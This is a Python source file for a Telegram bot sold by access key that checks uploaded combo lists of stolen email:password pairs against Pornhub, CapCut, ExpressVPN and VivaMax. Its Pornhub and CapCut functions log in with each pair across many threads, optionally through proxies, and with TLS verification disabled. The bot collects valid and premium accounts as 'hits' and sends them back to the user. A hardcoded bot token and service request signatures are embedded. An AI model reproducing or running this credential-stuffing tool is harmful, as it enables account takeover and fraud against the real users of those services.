# bot.py — Multi-Checker Master Bot (Accurate Integrations)
import os
import sys
import time
import json
import asyncio
import threading
import uuid
import nest_asyncio
import glob
import shutil
import signal
import random
import urllib.parse
import requests
import re
from io import BytesIO
from pathlib import Path
from datetime import datetime, timedelta
from concurrent.futures import ThreadPoolExecutor

from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, InputFile, ChatMember
from telegram.constants import ParseMode, ChatMemberStatus
from telegram.ext import (
    Application, CommandHandler, CallbackQueryHandler,
    MessageHandler, filters, ContextTypes, ConversationHandler
)
from telegram.request import HTTPXRequest

# --- TERMUX ASYNC FIX ---
nest_asyncio.apply()

# --- SIGNAL FIX FOR THREADS ---
_original_signal = signal.signal
def _patched_signal(signalnum, handler):
    try: return _original_signal(signalnum, handler)
    except ValueError: pass
signal.signal = _patched_signal

# ============================================================
# CONFIG & STATE
# ============================================================
BOT_TOKEN = "9289900900:AAEeWuj52N4Y2ZjBVLcLSgjDdagj1zJJmlM"
OWNER_ID = 9071386675
DB_FILE = Path("database.json")
RESULTS_DIR = Path("sessions")
RESULTS_DIR.mkdir(exist_ok=True)

FORCE_CHANNELS = [
    {"id": "@nafaelmain1", "title": "Main Channel", "link": "https://t.me/nafaelmain1"},
    {"id": "@nafaelddc", "title": "Backup Channel", "link": "https://t.me/nafaelddc"},
]

(
    MAIN_MENU, WAIT_KEY, WAIT_COMBO,
    WAIT_THREADS, ADMIN_MENU,
    ADMIN_GEN_HOURS, ADMIN_GEN_COUNT,
    ADMIN_BROADCAST, ADMIN_REVOKE_INPUT
) = range(9)

# ============================================================
# LOGIC: PORNHUB (Extracted from porn.py)
# ============================================================
PH_HOME = "https://www.pornhub.com"
PH_LOGIN = f"{PH_HOME}/login"
PH_AUTH = f"{PH_HOME}/front/authenticate"
PH_SUBS = f"{PH_HOME}/subscriptions"

PH_BADKEYS = ("incorrect password", "wrong password", "invalid password", "invalid username", "account not found", "user not found", "login failed")
PH_PATTERN = re.compile(r"^[A-Za-z0-9._%+\-]+@[A-Za-z0-9.\-]+\.[A-Za-z]{2,}$")

def ph_extract(content):
    items = []
    seen = set()
    # Regex from your file
    pair_re = re.compile(r'"(?:email|username|login|user)"\s*:\s*"([^"\s@]+@[^"\s]+\.[^"\s]{2,})"[^{}]{0,300}?"(?:password|passwd|pwd|pass)"\s*:\s*"([^"\n\r\t]{3,200})"', re.IGNORECASE)
    entry_re = re.compile(r'(?:email|username|login|user)\s*[:=]\s*([a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,})[^\n]{0,80}?(?:password|passwd|pwd|pass)\s*[:=]\s*([^\s,;|]{3,200})', re.IGNORECASE)
    token_re = re.compile(r'([a-zA-Z0-9._%+\-]+@[a-zA-Z0-9.\-]+\.[a-zA-Z]{2,}):([^\s|,;>"\']+)')
    
    # Simple line extractor
    for line in content.splitlines():
        line = line.strip()
        if ":" in line and "@" in line:
            head, _, tail = line.partition(":")
            if "@" in head and "@" not in tail:
                pw = tail.split("|")[0].strip()
                tag = f"{head.lower()}:{pw}"
                if tag not in seen and PH_PATTERN.match(head):
                    seen.add(tag); items.append(tag)
    return items

def ph_verify(email, password, proxy=None, timeout=25.0):
    try:
        s = requests.Session()
        if proxy: s.proxies = {"http": proxy, "https": proxy}
        s.verify = False
        
        headers = {
            "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0 Safari/537.36"
        }
        
        # 1. Get CSRF
        r = s.get(PH_LOGIN, headers=headers, timeout=timeout)
        m = re.search(r'name=["\']token["\']\s+value=["\']([^"\']+)', r.text)
        if not m: return "FAIL", ""
        csrf = m.group(1)
        
        # 2. Login
        headers.update({"content-type": "application/x-www-form-urlencoded", "x-requested-with": "XMLHttpRequest", "origin": PH_HOME, "referer": PH_LOGIN})
        r = s.post(PH_AUTH, data={"email": email, "password": password, "token": csrf, "from": "pc_login_modal_:index"}, headers=headers, timeout=timeout)
        
        d = r.json()
        if str(d.get("success")) != "1": 
            return "FAIL", ""
            
        prem = str(d.get("premium_redirect_cookie")) == "1"
        username = d.get("username", "")
        
        # 3. Inspect Subscriptions (optional, from original script)
        counts = {"models": 0, "channels": 0, "pornstars": 0}
        try:
            sr = s.get(PH_SUBS, headers=headers, timeout=timeout)
            html = sr.text
            if 'var isLoggedIn = "1"' in html:
                for cat in ("models", "channels", "pornstars"):
                    cm = re.search(rf'data-type="{cat}"\s+data-count="(\d+)"', html)
                    if cm: counts[cat] = int(cm.group(1))
        except: pass
        
        info = f"Plan: {'Premium' if prem else 'Free'} | User: {username} | models={counts['models']} channels={counts['channels']}"
        return ("HIT" if prem else "FREE"), info
    except Exception:
        return "FAIL", ""

# ============================================================
# LOGIC: CAPCUT (Extracted from Capcut Checker)
# ============================================================
CC_HEADERS = {
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Safari/537.36",
    "Accept": "application/json, text/plain, */*",
    "Accept-Language": "en-GB,en-US;q=0.9,en;q=0.8",
    "sec-ch-ua": '"Chromium";v="137", "Not/A)Brand";v="24"',
    "sec-ch-ua-mobile": "?0",
    "sec-ch-ua-platform": '"Linux"'
}

def cc_extract(source, left, right):
    try:
        start = source.find(left)
        if start == -1: return ""
        start += len(left)
        end = source.find(right, start)
        if end == -1: return ""
        return source[start:end].strip()
    except: return ""

def cc_format_date(ts):
    try:
        if not ts: return "N/A"
        return datetime.fromtimestamp(int(ts)).strftime("%Y-%m-%d")
    except: return "N/A"

def capcut_verify(email, password, proxy=None):
    proxy_dict = {'http': proxy, 'https': proxy} if proxy else None
    for attempt in range(2):
        try:
            session = requests.Session()
            email_enc = urllib.parse.quote(email)
            pass_enc = urllib.parse.quote(password)

            login_url = "https://www.capcut.com/passport/web/email/login/?aid=348188&account_sdk_source=web&passport_jssdk_version=1.0.7-beta.2&language=en&verifyFp=verify_mbf3u5tl_oZllcT6P_XZ9g_4WNW_A2UT_Sibk0A4qyiRE"
            login_headers = CC_HEADERS.copy()
            login_headers.update({
                "host": "www.capcut.com",
                "content-type": "application/x-www-form-urlencoded",
                "x-tt-passport-csrf-token": "d02afa0bff281ee9dcdc36aa3aa38d8f",
                "origin": "https://www.capcut.com",
                "referer": "https://www.capcut.com/login"
            })
            login_data = f"mix_mode=1&email={email_enc}&password={pass_enc}&fixed_mix_mode=1"

            req = session.post(login_url, data=login_data, headers=login_headers, proxies=proxy_dict, timeout=15)
            res = req.text

            if '"message":"success"' in res or '"app_id"' in res or '"user_id"' in res:
                app_id = cc_extract(res, '"app_id":', ',"')
                screen_name = cc_extract(res, '"screen_name":"', '"')

                sub_url = "https://commerce-api-sg.capcut.com/commerce/v3/trade/subscription_infos"
                sub_data = f'{{"scene":["vip"],"vip_levels":["vip"],"app_id":{app_id}}}'
                
                sub_headers = CC_HEADERS.copy()
                sub_headers.update({
                    "Host": "commerce-api-sg.capcut.com",
                    "sign-ver": "1",
                    "sign": "2832a2ea2f27fad70d2d050280945b91",
                    "Content-Type": "application/json",
                    "appid": app_id,
                    "device-time": str(int(time.time())),
                    "Origin": "https://www.capcut.com"
                })

                sub_req = session.post(sub_url, data=sub_data, headers=sub_headers, proxies=proxy_dict, timeout=15)
                sub_res = sub_req.text

                plan = cc_extract(sub_res, '"display_subscription_info":"', '",')
                expiry = cc_format_date(cc_extract(sub_res, '"vip_end_time":', ',"'))

                if plan and "Pro" in plan: status = "PREMIUM"
                elif '"is_vip":true' in sub_res: status = "PREMIUM"
                else: status = "FREE"

                info = f"Name: {screen_name or 'N/A'} | Plan: {plan or 'No Sub'} | Exp: {expiry}"
                return status, info
            elif 'doesn\'t match' in res or 'Username or password' in res or '"error_code":1009' in res or '"message":"error"' in res:
                return "BAD", "Invalid credentials"
            else:
                time.sleep(1)
        except Exception:
            time.sleep(1)
    return "ERROR", "Request failed"

# ============================================================
# DATABASE MANAGER
# ============================================================
def load_db():
    if not DB_FILE.exists(): return {"users": {}, "keys": {}, "settings": {"maintenance": False}, "all_users": []}
    try:
        db = json.loads(DB_FILE.read_text())
        if "settings" not in db: db["settings"] = {"maintenance": False}
        if "all_users" not in db: db["all_users"] = []
        return db
    except: return {"users": {}, "keys": {}, "settings": {"maintenance": False}, "all_users": []}

def save_db(data): DB_FILE.write_text(json.dumps(data, indent=2))

def check_access(user_id):
    if user_id == OWNER_ID: return True, "Owner"
    db = load_db()
    if str(user_id) not in db["all_users"]:
        db["all_users"].append(str(user_id))
        save_db(db)
    if db["settings"].get("maintenance", False): return False, "Maintenance"
    user = db["users"].get(str(user_id))
    if not user: return False, "No Key"
    exp = user.get("expires", 0)
    if exp == 0 or exp > time.time(): return True, "Active"
    return False, "Expired"

def redeem_key(user_id, key_code):
    db = load_db()
    key = db["keys"].get(key_code)
    if not key or key.get("used_by"): return False, "Invalid or used key."
    hours = key.get("hours", 24)
    expires = time.time() + (hours * 3600) if hours != 999999 else 0
    db["users"][str(user_id)] = {"expires": expires}
    key["used_by"] = str(user_id)
    key["used_at"] = time.time()
    save_db(db)
    return True, f"Key redeemed for {hours} hours!"

# ============================================================
# FORCE JOIN GATE
# ============================================================
async def gate(update: Update, context: ContextTypes.DEFAULT_TYPE) -> bool:
    user = update.effective_user
    if user.id == OWNER_ID: return True

    missing = []
    for ch in FORCE_CHANNELS:
        try:
            member = await context.bot.get_chat_member(chat_id=ch["id"], user_id=user.id)
            if member.status in (ChatMemberStatus.LEFT, ChatMemberStatus.BANNED): missing.append(ch)
        except: pass

    if missing:
        text = "<b>Join required</b>\n\nJoin these channels first:\n"
        rows = [[InlineKeyboardButton(f"Join {ch['title']}", url=ch["link"])] for ch in missing]
        rows.append([InlineKeyboardButton("✅ I Joined - Check Again", callback_data="check_join")])
        
        if update.callback_query:
            await update.callback_query.answer()
            await update.callback_query.edit_message_text(text, reply_markup=InlineKeyboardMarkup(rows), parse_mode=ParseMode.HTML)
        else:
            await update.message.reply_text(text, reply_markup=InlineKeyboardMarkup(rows), parse_mode=ParseMode.HTML)
        return False

    has, msg = check_access(user.id)
    if not has:
        if msg == "Maintenance":
            text = "<b>🛠️ Bot is under maintenance</b>\n\nPlease try again later."
            kb = None
        else:
            text = f"<b>Key Required</b>\n\nStatus: <code>{msg}</code>\nGet a key from admin, then press Redeem."
            kb = InlineKeyboardMarkup([
                [InlineKeyboardButton("🔑 Redeem Key", callback_data="redeem")],
                [InlineKeyboardButton("« Menu", callback_data="back_main")]
            ])
            
        if update.callback_query:
            await update.callback_query.answer()
            await update.callback_query.edit_message_text(text, reply_markup=kb, parse_mode=ParseMode.HTML)
        else:
            await update.message.reply_text(text, reply_markup=kb, parse_mode=ParseMode.HTML)
        return False
    return True

# ============================================================
# UI GENERATORS
# ============================================================
def main_keyboard(uid):
    rows = [
        [InlineKeyboardButton("▶ Pornhub", callback_data="svc:pornhub")],
        [InlineKeyboardButton("▶ ExpressVPN", callback_data="svc:expressvpn")],
        [InlineKeyboardButton("▶ VivaMax", callback_data="svc:vivamax")],
        [InlineKeyboardButton("▶ CapCut", callback_data="svc:capcut")],
        [InlineKeyboardButton("🔑 Redeem Key", callback_data="redeem")],
    ]
    if uid == OWNER_ID: rows.append([InlineKeyboardButton("🛠 Admin Panel", callback_data="admin")])
    return InlineKeyboardMarkup(rows)

def admin_keyboard():
    db = load_db()
    m_status = "ON 🔴" if db["settings"].get("maintenance") else "OFF 🟢"
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("🔑 Gen Key", callback_data="adm:gen")],
        [InlineKeyboardButton("👥 Users", callback_data="adm:users"), InlineKeyboardButton("🔴 Revoke User", callback_data="adm:revoke")],
        [InlineKeyboardButton("📢 Broadcast", callback_data="adm:broadcast")],
        [InlineKeyboardButton(f"Maintenance: {m_status}", callback_data="adm:maint")],
        [InlineKeyboardButton("« Back", callback_data="back_main")]
    ])

def thread_kb():
    return InlineKeyboardMarkup([
        [InlineKeyboardButton("5", callback_data="thr:5"), InlineKeyboardButton("10", callback_data="thr:10"), InlineKeyboardButton("25", callback_data="thr:25")],
        [InlineKeyboardButton("50", callback_data="thr:50"), InlineKeyboardButton("100", callback_data="thr:100")],
        [InlineKeyboardButton("« Cancel", callback_data="back_main")]
    ])

# ============================================================
# HANDLERS
# ============================================================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if not await gate(update, context): return MAIN_MENU
    has, msg = check_access(update.effective_user.id)
    text = f"<b>Multi-Checker Bot</b>\n\nAccess: <code>{msg}</code>\nPick a tool:"
    await update.message.reply_text(text, reply_markup=main_keyboard(update.effective_user.id), parse_mode=ParseMode.HTML)
    return MAIN_MENU

async def check_join_cb(update: Update, context: ContextTypes.DEFAULT_TYPE):
    if await gate(update, context):
        await update.callback_query.edit_message_text("<b>Verified!</b>\nPick a tool:", reply_markup=main_keyboard(update.effective_user.id), parse_mode=ParseMode.HTML)
    return MAIN_MENU

async def back_main(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    await q.edit_message_text("<b>Multi-Checker Bot</b>\nPick a tool:", reply_markup=main_keyboard(update.effective_user.id), parse_mode=ParseMode.HTML)
    return MAIN_MENU

async def service_chosen(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    if not await gate(update, context): return MAIN_MENU

    tool = q.data.split(":")[1]
    context.user_data["tool"] = tool
    await q.edit_message_text(f"<b>{tool.upper()} Selected</b>\n\nDrop your combo <code>.txt</code> file now.", parse_mode=ParseMode.HTML)
    return WAIT_COMBO

async def receive_combo(update: Update, context: ContextTypes.DEFAULT_TYPE):
    tool = context.user_data.get("tool")
    doc = update.message.document
    if not doc or not doc.file_name.endswith(".txt"):
        await update.message.reply_text("Send a `.txt` file.")
        return WAIT_COMBO

    uid = update.effective_user.id
    path = RESULTS_DIR / f"{uid}_{int(time.time())}.txt"
    tg = await doc.get_file()
    await tg.download_to_drive(custom_path=str(path))
    
    context.user_data["combo_path"] = path
    lines = sum(1 for _ in path.open("r", encoding="utf-8", errors="ignore"))
    
    await update.message.reply_text(f"File loaded: <b>{lines} lines</b>.\n\nChoose threads below:", reply_markup=thread_kb(), parse_mode=ParseMode.HTML)
    return WAIT_THREADS

async def thread_chosen(update: Update, context: ContextTypes.DEFAULT_TYPE):
    q = update.callback_query
    await q.answer()
    if q.data == "back_main": return await back_main(update, context)
    
    threads = int(q.data.split(":")[1])
    tool = context.user_data["tool"]
    await q.delete_message()
    
    msg = await context.bot.send_message(chat_id=update.effective_user.id, text=f"🚀 Initializing <b>{tool.upper()}</b>...\nTarget: 0 hits", parse_mode=ParseMode.HTML)
    asyncio.create_task(run_checker_task(update, context, msg, tool, context.user_data["combo_path"], threads))
    return ConversationHandler.END

# --- CHECKER EXECUTION ---
async def run_checker_task(update, context, msg, tool, combo_path, threads):
    uid = update.effective_user.id
    loop = asyncio.get_running_loop()
    hits_file = RESULTS_DIR / f"{uuid.uuid4().hex[:8]}_hits.txt"
    state = {"hits": 0, "fails": 0, "running": True}

    def sync_work():
        hits_data = []
        try:
            with open(combo_path, "r") as f: content = f.read()
            
            if tool == "pornhub":
                combos = ph_extract(content)
                def check_one(c):
                    e, _, p = c.partition(":")
                    st, info = ph_verify(e, p)
                    if st == "HIT":
                        hits_data.append(f"{c} | {info}")
                        state["hits"] += 1
                    else: state["fails"] += 1
                with ThreadPoolExecutor(max_workers=threads) as ex: list(ex.map(check_one, combos))

            elif tool == "expressvpn":
                from expressvpn import ExpressVPNChecker
                checker = ExpressVPNChecker()
                accounts = [line.strip() for line in content.splitlines() if line.strip()]
                def worker(acc):
                    if ":" in acc:
                        e, p = acc.split(":", 1)
                        checker.check_account(e, p, None)
                        state["hits"] = checker.hits_premium + checker.hits_free
                        state["fails"] = checker.invalid
                with ThreadPoolExecutor(max_workers=threads) as ex: list(ex.map(worker, accounts))
                if os.path.exists("ExpressVPN_Results/valid.txt"): shutil.copy("ExpressVPN_Results/valid.txt", str(hits_file))

            elif tool == "vivamax":
                from vivafix import VivaMaxChecker
                checker = VivaMaxChecker()
                accounts = checker.process_accounts_from_file(combo_path)
                checker.total_accounts = len(accounts)
                def worker(acc):
                    checker.worker(acc)
                    state["hits"] = checker.hits
                    state["fails"] = checker.fails
                with ThreadPoolExecutor(max_workers=threads) as ex: list(ex.map(worker, accounts))
                checker.save_results(0)
                files = glob.glob("*_hits.txt")
                if files: shutil.copy(max(files, key=os.path.getmtime), str(hits_file))

            elif tool == "capcut":
                accounts = [line.strip() for line in content.splitlines() if ":" in line]
                def check_one(acc):
                    e, _, p = acc.partition(":")
                    st, info = capcut_verify(e.strip(), p.strip(), None)
                    if st in ("PREMIUM", "FREE"):
                        hits_data.append(f"{acc} | {st} | {info}")
                        state["hits"] += 1
                    else: state["fails"] += 1
                with ThreadPoolExecutor(max_workers=threads) as ex: list(ex.map(check_one, accounts))
                    
            if hits_data: hits_file.write_text("\n\n".join(hits_data))
        except Exception as e:
            state["error"] = str(e)
        finally:
            state["running"] = False

    loop.run_in_executor(None, sync_work)
    while state["running"]:
        await asyncio.sleep(1.5)
        try: await msg.edit_text(f"🚀 Running <b>{tool.upper()}</b>...\n\n✅ Hits: {state['hits']}\n❌ Fails: {state['fails']}", parse_mode=ParseMode.HTML)
        except: pass

    if "error" in state:
        return await msg.edit_text(f"❌ Checker error: `{state['error']}`", parse_mode=ParseMode.MARKDOWN)

    if hits_file.exists() and hits_file.stat().st_size > 0:
        with open(hits_file, "rb") as f:
            await context.bot.send_document(chat_id=uid, document=f, filename=f"{tool}_results.txt", caption=f"✅ {tool.upper()} complete!\nHits: {state['hits']}")
    else:
        await msg.edit_text(f"⚠️ Finished. No hits found.")

# ============================================================
# ADMIN FLOW
# ============================================================
async def admin_cb(update, context):
    if update.effective_user.id != OWNER_ID: return MAIN_MENU
    await update.callback_query.edit_message_text("<b>Admin Panel</b>", reply_markup=admin_keyboard(), parse_mode=ParseMode.HTML)
    return ADMIN_MENU

async def admin_users_cb(update, context):
    if update.effective_user.id != OWNER_ID: return MAIN_MENU
    db = load_db()
    users = db["all_users"]
    txt = f"<b>Total Users:</b> {len(users)}\n\n"
    for u in users[-20:]:
        try:
            chat = await context.bot.get_chat(int(u))
            username = f"@{chat.username}" if chat.username else "None"
            txt += f"• <code>{u}</code> | {username}\n"
        except:
            txt += f"• <code>{u}</code>\n"
            
    kb = InlineKeyboardMarkup([[InlineKeyboardButton("« Back", callback_data="admin")]])
    await update.callback_query.edit_message_text(txt, reply_markup=kb, parse_mode=ParseMode.HTML)
    return ADMIN_MENU

async def admin_gen_cb(update, context):
    if update.effective_user.id != OWNER_ID: return MAIN_MENU
    await update.callback_query.edit_message_text("Enter key validity in hours (e.g. 24):")
    return ADMIN_GEN_HOURS

async def admin_gen_hours(update, context):
    try:
        context.user_data["gen_hours"] = int(update.message.text)
        await update.message.reply_text("How many keys to generate? (e.g. 5):")
        return ADMIN_GEN_COUNT
    except ValueError:
        await update.message.reply_text("Invalid number. /start")
        return MAIN_MENU

async def admin_gen_count(update, context):
    try:
        count = int(update.message.text)
        hrs = context.user_data.get("gen_hours", 24)
        db = load_db()
        keys = []
        for _ in range(count):
            k = f"NF-{uuid.uuid4().hex[:8].upper()}"
            db["keys"][k] = {"hours": hrs, "used_by": None}
            keys.append(f"<code>{k}</code>")
        save_db(db)
        await update.message.reply_text(f"<b>Generated {count} Keys</b>\n\n" + "\n".join(keys), reply_markup=admin_keyboard(), parse_mode=ParseMode.HTML)
        return ADMIN_MENU
    except ValueError:
        await update.message.reply_text("Invalid number. /start")
        return MAIN_MENU

async def admin_maint_cb(update, context):
    if update.effective_user.id != OWNER_ID: return MAIN_MENU
    db = load_db()
    curr = db["settings"].get("maintenance", False)
    db["settings"]["maintenance"] = not curr
    save_db(db)
    await update.callback_query.edit_message_text("<b>Admin Panel</b>", reply_markup=admin_keyboard(), parse_mode=ParseMode.HTML)
    return ADMIN_MENU

async def admin_revoke_cb(update, context):
    if update.effective_user.id != OWNER_ID: return MAIN_MENU
    await update.callback_query.edit_message_text("Enter the User ID to revoke access:")
    return ADMIN_REVOKE_INPUT

async def admin_revoke_input(update, context):
    uid = update.message.text.strip()
    db = load_db()
    if uid in db["users"]:
        del db["users"][uid]
        save_db(db)
        await update.message.reply_text(f"✅ Access revoked for <code>{uid}</code>.", reply_markup=admin_keyboard(), parse_mode=ParseMode.HTML)
    else:
        await update.message.reply_text("❌ User not found in active database.", reply_markup=admin_keyboard())
    return ADMIN_MENU

async def admin_broadcast_cb(update, context):
    if update.effective_user.id != OWNER_ID: return MAIN_MENU
    await update.callback_query.edit_message_text("Enter the broadcast message:")
    return ADMIN_BROADCAST

async def admin_broadcast_input(update, context):
    msg = update.message.text
    db = load_db()
    users = db["all_users"]
    await update.message.reply_text(f"📣 Sending to {len(users)} users...")
    
    count = 0
    for u in users:
        try:
            await context.bot.send_message(chat_id=int(u), text=f"📢 <b>BROADCAST</b>\n\n{msg}", parse_mode=ParseMode.HTML)
            count += 1
            await asyncio.sleep(0.05)
        except: pass
        
    await update.message.reply_text(f"✅ Sent to {count} users.", reply_markup=admin_keyboard())
    return ADMIN_MENU

async def redeem_cb(update, context):
    await update.callback_query.edit_message_text("Send your key (NF-XXXXXXXX):")
    return WAIT_KEY

async def receive_key(update, context):
    ok, msg = redeem_key(update.effective_user.id, update.message.text.strip())
    await update.message.reply_text(f"{'✅' if ok else '❌'} {msg}", reply_markup=main_keyboard(update.effective_user.id))
    return MAIN_MENU

# ============================================================
# MAIN
# ============================================================
async def run_bot():
    print("🚀 Booting Master Bot (Accurate)...", flush=True)
    req = HTTPXRequest(connect_timeout=30, read_timeout=30, write_timeout=30, pool_timeout=30)
    app = Application.builder().token(BOT_TOKEN).request(req).get_updates_request(req).build()

    conv = ConversationHandler(
        entry_points=[CommandHandler("start", start)],
        states={
            MAIN_MENU: [
                CallbackQueryHandler(check_join_cb, pattern="^check_join$"),
                CallbackQueryHandler(service_chosen, pattern="^svc:"),
                CallbackQueryHandler(redeem_cb, pattern="^redeem$"),
                CallbackQueryHandler(back_main, pattern="^back_main$"),
                CallbackQueryHandler(admin_cb, pattern="^admin$"),
            ],
            WAIT_KEY: [MessageHandler(filters.TEXT & ~filters.COMMAND, receive_key)],
            WAIT_COMBO: [MessageHandler(filters.Document.ALL, receive_combo)],
            WAIT_THREADS: [CallbackQueryHandler(thread_chosen, pattern="^thr:")],
            ADMIN_MENU: [
                CallbackQueryHandler(admin_gen_cb, pattern="^adm:gen$"),
                CallbackQueryHandler(admin_users_cb, pattern="^adm:users$"),
                CallbackQueryHandler(admin_revoke_cb, pattern="^adm:revoke$"),
                CallbackQueryHandler(admin_broadcast_cb, pattern="^adm:broadcast$"),
                CallbackQueryHandler(admin_maint_cb, pattern="^adm:maint$"),
                CallbackQueryHandler(back_main, pattern="^back_main$"),
            ],
            ADMIN_GEN_HOURS: [MessageHandler(filters.TEXT & ~filters.COMMAND, admin_gen_hours)],
            ADMIN_GEN_COUNT: [MessageHandler(filters.TEXT & ~filters.COMMAND, admin_gen_count)],
            ADMIN_REVOKE_INPUT: [MessageHandler(filters.TEXT & ~filters.COMMAND, admin_revoke_input)],
            ADMIN_BROADCAST: [MessageHandler(filters.TEXT & ~filters.COMMAND, admin_broadcast_input)],
        },
        fallbacks=[CommandHandler("start", start)],
        allow_reentry=True,
    )
    
    app.add_handler(conv)
    
    async with app:
        await app.initialize()
        await app.start()
        await app.updater.start_polling(drop_pending_updates=True)
        print("✅ Bench live.", flush=True)
        while True: await asyncio.sleep(3600)

if __name__ == "__main__":
    try: asyncio.run(run_bot())
    except KeyboardInterrupt: print("\n🛑 Stopped.")